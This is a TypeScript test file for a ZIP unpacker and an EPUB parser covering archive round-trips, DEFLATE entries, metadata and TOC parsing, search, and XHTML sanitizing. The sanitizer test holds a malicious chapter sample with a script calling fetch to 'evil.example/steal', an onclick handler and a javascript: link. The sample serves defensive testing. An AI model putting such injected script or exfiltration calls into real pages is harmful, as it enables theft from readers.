import { describe, expect, test } from "bun:test";
import {
  buildSampleSystemsEpub,
  parseEpubArchive,
  sanitizeChapterXhtml,
  searchBookChapters,
} from "../src/epub-parser";
import { createStoreZipArchive, unpackZipArchive } from "../src/zip-archive";

describe("Native PKZIP Central Directory Unpacker & Builder", () => {
  test("packs and unpacks multi-file binary archives with CRC32 integrity", async () => {
    const archive = createStoreZipArchive([
      { path: "mimetype", data: "application/epub+zip" },
      { path: "nested/hello.txt", data: "Hello OCF Container ✓" },
    ]);

    const unpacked = await unpackZipArchive(archive);
    expect(unpacked.size).toBe(2);
    expect(new TextDecoder().decode(unpacked.get("mimetype")!)).toBe("application/epub+zip");
    expect(new TextDecoder().decode(unpacked.get("nested/hello.txt")!)).toBe(
      "Hello OCF Container ✓"
    );
  });

  test("supports DEFLATE-compressed ZIP entries via standard DecompressionStream", async () => {
    // Compress payload with CompressionStream('deflate-raw') and wrap in a ZIP Method 8 entry
    const rawText = "Deflate compressed EPUB XHTML chapter payload ".repeat(15);
    const rawBytes = new TextEncoder().encode(rawText);

    const cs = new CompressionStream("deflate-raw");
    const writer = cs.writable.getWriter();
    void writer.write(rawBytes);
    void writer.close();
    const compressed = new Uint8Array(await new Response(cs.readable).arrayBuffer());

    // Build minimal single-file Method-8 ZIP buffer manually
    const nameBytes = new TextEncoder().encode("chapter.xhtml");
    const loc = new Uint8Array(30 + nameBytes.length);
    const lv = new DataView(loc.buffer);
    lv.setUint32(0, 0x04034b50, true);
    lv.setUint16(8, 8, true); // Method 8 = DEFLATE
    lv.setUint32(18, compressed.length, true);
    lv.setUint32(22, rawBytes.length, true);
    lv.setUint16(26, nameBytes.length, true);
    loc.set(nameBytes, 30);

    const cenOffset = loc.length + compressed.length;
    const cen = new Uint8Array(46 + nameBytes.length);
    const cv = new DataView(cen.buffer);
    cv.setUint32(0, 0x02014b50, true);
    cv.setUint16(10, 8, true); // Method 8 = DEFLATE
    cv.setUint32(20, compressed.length, true);
    cv.setUint32(24, rawBytes.length, true);
    cv.setUint16(28, nameBytes.length, true);
    cv.setUint32(42, 0, true);
    cen.set(nameBytes, 46);

    const eocd = new Uint8Array(22);
    const ev = new DataView(eocd.buffer);
    ev.setUint32(0, 0x06054b50, true);
    ev.setUint16(8, 1, true);
    ev.setUint16(10, 1, true);
    ev.setUint32(12, cen.length, true);
    ev.setUint32(16, cenOffset, true);

    const fullZip = new Uint8Array(cenOffset + cen.length + 22);
    fullZip.set(loc, 0);
    fullZip.set(compressed, loc.length);
    fullZip.set(cen, cenOffset);
    fullZip.set(eocd, cenOffset + cen.length);

    const extracted = await unpackZipArchive(fullZip);
    expect(new TextDecoder().decode(extracted.get("chapter.xhtml")!)).toBe(rawText);
  });
});

describe("OCF EPUB 2/3 Package Parser, Sanitizer & Full-Book Search", () => {
  test("parses container.xml -> OPF metadata/manifest/spine/nav TOC and indexes chapter search", async () => {
    const epubBytes = buildSampleSystemsEpub();
    const book = await parseEpubArchive(epubBytes);

    expect(book.metadata.title).toBe("Principles of Low-Verbosity Systems Architecture");
    expect(book.metadata.creator).toBe("Jinto Josan");
    expect(book.chapters).toHaveLength(3);
    expect(book.toc).toHaveLength(3);
    expect(book.toc[1]?.label).toContain("Append-Only Logs");

    const hits = searchBookChapters(book, "Bitcask");
    expect(hits).toHaveLength(1);
    expect(hits[0]?.chapterIndex).toBe(1);
  });

  test("neutralizes malicious scripts, inline event handlers, and javascript: URIs in untrusted EPUBs", () => {
    const maliciousXhtml = `<html><body>
      <h1>Untrusted Book</h1>
      <script>fetch('https://evil.example/steal')</script>
      <p onclick="alert(1)">Safe paragraph <a href="javascript:evil()">link</a></p>
    </body></html>`;

    const res = sanitizeChapterXhtml(maliciousXhtml, "OEBPS/ch1.xhtml", new Map());
    expect(res.sanitizedHtml).not.toContain("<script");
    expect(res.sanitizedHtml).not.toContain("onclick");
    expect(res.sanitizedHtml).not.toContain("javascript:");
    expect(res.sanitizedHtml).toContain('<a href="#">link</a>');
    expect(res.inferredTitle).toBe("Untrusted Book");
  });
});
